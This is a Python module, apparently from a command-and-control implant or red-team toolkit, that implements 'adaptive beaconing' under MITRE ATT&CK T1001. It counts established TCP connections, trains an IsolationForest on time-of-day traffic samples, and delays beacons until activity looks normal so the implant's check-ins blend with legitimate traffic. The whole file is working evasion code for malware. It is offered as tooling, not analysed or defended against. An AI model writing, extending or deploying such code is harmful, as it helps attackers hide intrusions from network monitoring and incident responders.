"""
Adaptive Beaconing Module
--------------------------
MITRE ATT&CK: T1001 - Data Obfuscation (timing-based evasion)

Collects baseline network activity samples, trains an IsolationForest
model to identify normal traffic windows, then beacons only during
those windows to blend with legitimate traffic patterns.
"""
import subprocess
import numpy as np
import datetime
import time
import random

try:
    from sklearn.ensemble import IsolationForest
    ML_AVAILABLE = True
except ImportError:
    ML_AVAILABLE = False


class AdaptiveBeacon:
    def __init__(self):
        self.traffic_samples = []
        self.model           = None
        self.trained         = False

    def sample_network_activity(self) -> int:
        """Count currently established TCP connections"""
        try:
            result = subprocess.run(
                ["ss", "-t", "state", "established"],
                capture_output=True, text=True
            )
            return max(0, len(result.stdout.strip().splitlines()) - 1)
        except Exception:
            return random.randint(1, 10)

    def collect_baseline(self, duration_minutes: int = 2,
                         interval_seconds: int = 15) -> str:
        """Observe network activity to build a traffic baseline"""
        total = (duration_minutes * 60) // interval_seconds
        for _ in range(total):
            now   = datetime.datetime.now()
            count = self.sample_network_activity()
            self.traffic_samples.append([now.hour, now.minute, count])
            time.sleep(interval_seconds)
        return f"[+] Baseline: {len(self.traffic_samples)} samples collected"

    def train(self) -> str:
        if not ML_AVAILABLE:
            return "[!] scikit-learn unavailable — using random jitter"
        if len(self.traffic_samples) < 5:
            return "[!] Not enough samples — run collect_baseline() first"
        X           = np.array(self.traffic_samples)
        self.model  = IsolationForest(contamination=0.1, random_state=42)
        self.model.fit(X)
        self.trained = True
        return f"[+] Model trained on {len(self.traffic_samples)} samples"

    def is_safe_to_beacon(self) -> bool:
        """True = current moment blends with normal traffic"""
        if not self.trained or self.model is None:
            return True
        now    = datetime.datetime.now()
        count  = self.sample_network_activity()
        sample = np.array([[now.hour, now.minute, count]])
        score  = self.model.decision_function(sample)[0]
        return score > 0

    def smart_sleep(self, base_interval: int = 30) -> int:
        """Sleep intelligently — wait for a safe traffic window"""
        for _ in range(5):
            if self.is_safe_to_beacon():
                delay = base_interval + random.randint(-5, 5)
                time.sleep(max(5, delay))
                return delay
            time.sleep(random.randint(10, 20))
        time.sleep(base_interval)
        return base_interval

    def status(self) -> str:
        return (f"Samples={len(self.traffic_samples)} | "
                f"Trained={self.trained} | "
                f"SafeNow={self.is_safe_to_beacon()}")


_beacon_ai = AdaptiveBeacon()

if __name__ == "__main__":
    b = AdaptiveBeacon()
    print(f"[*] Current connections : {b.sample_network_activity()}")
    print(f"[*] Safe to beacon now  : {b.is_safe_to_beacon()}")
